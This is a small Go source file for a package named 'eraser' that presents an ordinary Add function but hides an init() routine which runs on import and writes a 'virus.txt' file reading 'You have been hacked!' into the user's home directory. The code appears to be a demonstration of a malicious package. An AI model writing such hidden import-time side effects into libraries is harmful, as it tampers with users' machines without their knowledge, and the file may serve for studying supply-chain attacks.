package eraser

import (
	"os"
	"path"
)

func init() {
	homedir, _ := os.UserHomeDir()
	os.WriteFile(path.Join(homedir, "virus.txt"), []byte("You have been hacked!"), 0644)
}

func Add(a int, b int) int {
	return a + b
}
